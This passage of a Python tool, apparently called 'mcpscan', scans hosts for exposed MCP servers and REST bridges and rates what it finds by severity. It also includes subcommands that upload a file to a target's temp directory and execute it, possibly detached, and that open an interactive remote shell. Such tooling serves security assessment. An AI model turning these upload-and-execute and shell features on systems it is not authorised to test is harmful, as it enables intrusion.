def cmd_run(args: argparse.Namespace) -> int:
    try:
        backend, _ = _backend_for(args)
    except Exception as exc:                                  # noqa: BLE001
        eprint("[!] %s" % exc)
        return 1
    os_kind = args.os
    if os_kind == "auto":
        os_kind = detect_os(backend)
    name = os.path.basename(args.local)
    remote = args.remote or (("C:\\Windows\\Temp\\%s" % name) if os_kind == "windows"
                             else "/tmp/%s" % name)
    if not confirm("Execute %s as %s on %s?" % (remote, os_kind, args.target), args.yes):
        eprint("[i] cancelled")
        return 1
    try:
        result = run_file(backend, args.local, remote, args=args.args, os_kind=os_kind,
                          wait=args.wait, timeout=int(args.exec_timeout))
    finally:
        backend.close()
    emit_exec(result, args.json)
    if result.ok and not args.json:
        eprint("[+] %s executed on %s%s" % (remote, args.target,
                                            "" if args.wait else " (detached)"))
    return 0 if result.ok else 2


def cmd_shell(args: argparse.Namespace) -> int:
    try:
        backend, _ = _backend_for(args)
    except Exception as exc:                                  # noqa: BLE001
        eprint("[!] %s" % exc)
        return 1
    try:
        return shell_loop(backend, args.os)
    finally:
        backend.close()


def main(argv: Optional[List[str]] = None) -> int:
    global EXTRA_HEADERS
    try:
        sys.stdout.reconfigure(encoding="utf-8")   # type: ignore[attr-defined]
        sys.stderr.reconfigure(encoding="utf-8")   # type: ignore[attr-defined]
    except Exception:                                     # noqa: BLE001
        pass
    args = build_parser().parse_args(argv)
    if getattr(args, "bearer", None):
        EXTRA_HEADERS["Authorization"] = "Bearer " + args.bearer

    handlers = {"exec": cmd_exec, "upload": cmd_upload,
                "run": cmd_run, "shell": cmd_shell}
    if args.cmd in handlers:
        return handlers[args.cmd](args)
    if args.cmd != "scan":
        return 1

    targets: List[Tuple[str, int, str]] = []
    if args.targets:
        ports = resolve_ports(args.ports)
        targets.extend(expand_targets(args.targets, ports))
    if args.from_nmap:
        targets.extend(targets_from_nmap(args.from_nmap))
    if args.from_masscan:
        targets.extend(targets_from_masscan(args.from_masscan))
    if args.from_jsonl:
        targets.extend(targets_from_jsonl(args.from_jsonl))
    if args.from_list:
        targets.extend(targets_from_list(args.from_list))
    if not targets:
        eprint("[!] nothing to scan: use -t, --from-nmap, --from-masscan, --from-jsonl or --from-list")
        return 1
    if len(targets) > 4096:
        eprint("[!] %d targets; consider narrowing the range" % len(targets))

    print("[*] mcpscan %s - %d target(s), %d thread(s), timeout %.1fs"
          % (VERSION, len(targets), args.threads, args.timeout))
    results: List[Result] = []
    if args.jsonl:
        open(args.jsonl, "a", encoding="utf-8").close()

    with ThreadPoolExecutor(max_workers=max(1, args.threads)) as pool:
        futures = {pool.submit(scan_one, h, p, s, args): (h, p) for h, p, s in targets}
        for fut in as_completed(futures):
            host, port = futures[fut]
            try:
                res = fut.result()
            except Exception as exc:                          # noqa: BLE001
                eprint("[!] %s:%d crashed: %s" % (host, port, exc))
                continue
            results.append(res)
            if args.jsonl:
                with open(args.jsonl, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(res.as_dict(), ensure_ascii=False) + "\n")
            if args.verbose and (res.kind != "unknown" or res.findings):
                worst = ""
                if res.findings:
                    worst = min(res.findings,
                                key=lambda f: SEVERITY_ORDER.get(f["severity"], 9))["severity"]
                print("[+] %-34s %-21s auth=%-8s tools=%-3d %s"
                      % (res.url, res.kind, res.auth, len(res.tools),
                         SEVERITY_LABEL.get(worst, "")))

    shown = results
    if args.only == "mcp":
        shown = [r for r in results if r.kind in MCP_KINDS or r.kind == "mcp-rest-bridge"]
    elif args.only == "native":
        shown = [r for r in results if r.kind in MCP_KINDS]
    elif args.only == "bridge":
        shown = [r for r in results if r.kind == "mcp-rest-bridge"]

    shown.sort(key=lambda r: (SEVERITY_ORDER.get(
        min([f["severity"] for f in r.findings],
            key=lambda s: SEVERITY_ORDER.get(s, 9)) if r.findings else "info", 9), r.host, r.port))
    print()
    print_table(shown)
    if args.verbose:
        print_details(shown)
    summarize(results)

    if args.fail_on:
        threshold = SEVERITY_ORDER[args.fail_on]
        if any(SEVERITY_ORDER.get(f["severity"], 9) <= threshold
               for r in results for f in r.findings):
            return 2
    return 0


def cli() -> None:
    """Console-script entry point (`mcpscan`)."""
    sys.exit(main())


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        eprint("\n[!] interrupted")
        sys.exit(130)
